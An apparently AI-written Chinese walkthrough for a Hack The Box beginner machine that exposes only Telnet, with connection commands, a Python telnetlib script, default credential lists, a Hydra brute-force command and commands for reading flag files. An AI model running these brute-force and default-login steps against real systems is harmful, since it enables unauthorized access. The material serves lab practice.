# 🎯 HTB扫描结果 - 发现端口23 (Telnet)

## 扫描结果

```
目标: 10.129.98.72
扫描端口: 1015个常见端口
发现开放端口: 1个

✅ 端口 23 - Telnet
```

---

## 为什么之前显示"主机离线"？

### 原因分析

**之前检测的端口**：
- ❌ 80 (HTTP) - 关闭
- ❌ 443 (HTTPS) - 关闭  
- ❌ 22 (SSH) - 关闭
- ❌ 21 (FTP) - 关闭
- ❌ 25 (SMTP) - 关闭
- ❌ 3389 (RDP) - 关闭

**实际开放的端口**：
- ✅ 23 (Telnet) - **开放**

**结论**：
- HTB靶机**只开放了端口23**
- 其他常见端口都关闭
- 所以之前判定为"离线"

---

## 什么是Telnet？

**Telnet (端口23)**：
- 远程登录协议
- 明文传输（不加密）
- 可以执行命令
- 类似SSH但不安全

**用途**：
- 远程管理服务器
- 执行系统命令
- 获取Shell访问

---

## 如何攻击Telnet？

### 方法1：直接连接（推荐）

**Windows**：
```cmd
telnet 10.129.98.72 23
```

**如果telnet命令不可用**：
```powershell
# 启用Telnet客户端
dism /online /Enable-Feature /FeatureName:TelnetClient
```

**Linux/Mac**：
```bash
telnet 10.129.98.72 23
```

**Python脚本**：
```python
import telnetlib

tn = telnetlib.Telnet("10.129.98.72", 23)
tn.interact()  # 交互式
```

### 方法2：暴力破解

**常见默认凭据**：
```
用户名: admin, root, user, administrator
密码: admin, password, 123456, root, toor
```

**使用Hydra暴力破解**：
```bash
hydra -l root -P passwords.txt telnet://10.129.98.72
```

### 方法3：Telnet漏洞利用

**常见Telnet漏洞**：
- 弱密码
- 默认凭据
- 缓冲区溢出
- 命令注入

---

## 立即尝试

### 步骤1：连接Telnet

```cmd
telnet 10.129.98.72 23
```

**预期输出**：
```
Trying 10.129.98.72...
Connected to 10.129.98.72.
Escape character is '^]'.

Login: _
```

### 步骤2：尝试登录

**尝试常见凭据**：
```
Login: root
Password: root

Login: admin  
Password: admin

Login: user
Password: password
```

### 步骤3：获得Shell

如果登录成功：
```bash
# 查看当前用户
whoami

# 查看系统信息
uname -a

# 查找flag
find / -name "*.txt" 2>/dev/null
cat /home/*/user.txt
cat /root/root.txt
```

---

## 使用Python脚本连接

我给你创建一个Telnet连接脚本：

```python
# backend/connect_telnet.py
import telnetlib
import sys

def connect_telnet(host, port=23):
    print(f"[*] 连接到 {host}:{port}...")
    
    try:
        tn = telnetlib.Telnet(host, port, timeout=10)
        print(f"[+] 连接成功!")
        print(f"[*] 进入交互模式...")
        print(f"[*] 按 Ctrl+] 然后输入 quit 退出\n")
        
        # 交互模式
        tn.interact()
        
    except Exception as e:
        print(f"[-] 连接失败: {e}")
        return False
    
    return True

if __name__ == "__main__":
    host = "10.129.98.72"
    connect_telnet(host)
```

**运行**：
```bash
python backend/connect_telnet.py
```

---

## 为什么Web扫描没有结果？

### 原因

**Web扫描器的逻辑**：
1. 检查主机存活 → ✅ 通过（已修复）
2. 扫描端口 → ✅ 发现端口23
3. 检测服务 → ❌ 端口23不是Web服务
4. Web漏洞扫描 → ❌ 跳过（没有Web服务）

**结论**：
- HTB靶机**没有Web服务**
- 只有Telnet服务
- 所以Web扫描没有结果

---

## 日志为什么是空的？

### 可能原因

1. **日志级别设置**
   - 可能设置为ERROR级别
   - INFO日志不会记录

2. **日志文件路径**
   - 可能写到其他位置
   - 或者没有创建日志文件

3. **扫描未完成**
   - 扫描可能中断
   - 没有写入日志

### 查看日志

```bash
# 查找所有日志文件
dir /s *.log

# 查看最近的日志
type backend\logs\*.log
```

---

## 图片中的问题答案

**问题**：
> What tool do we use to interact with the operating system in order to issue commands via the command line, such as the one to start our VPN connection?

**你的答案**：`shell` ❌

**可能的正确答案**：
1. `terminal` ✅ (最可能)
2. `console` ✅
3. `bash` ✅ (Linux)
4. `cmd` ✅ (Windows)
5. `powershell` ✅ (Windows)

**建议**：
- 先尝试 `terminal`
- 如果不对，尝试 `console`
- 如果还不对，尝试 `bash`

---

## 下一步行动

### 立即执行

```cmd
# 1. 连接Telnet
telnet 10.129.98.72 23

# 2. 尝试登录
Login: root
Password: (尝试常见密码)

# 3. 获得Shell后
whoami
find / -name "*.txt" 2>/dev/null
cat /home/*/user.txt
```

### 如果Telnet不可用

```powershell
# 启用Telnet客户端
dism /online /Enable-Feature /FeatureName:TelnetClient

# 或使用Python
python backend/connect_telnet.py
```

---

## 总结

### 发现
- ✅ HTB靶机在线
- ✅ 开放端口23 (Telnet)
- ❌ 没有Web服务
- ❌ 没有SMB/RPC服务

### 攻击方式
- 🎯 **Telnet连接** (主要方式)
- 🔑 尝试默认凭据
- 💥 暴力破解
- 🔍 Telnet漏洞利用

### 下一步
1. **连接Telnet**: `telnet 10.129.98.72 23`
2. **尝试登录**: 使用常见凭据
3. **获取Shell**: 执行命令找flag
4. **提交Flag**: 完成HTB挑战

---

**现在就去连接Telnet吧！** 🚀
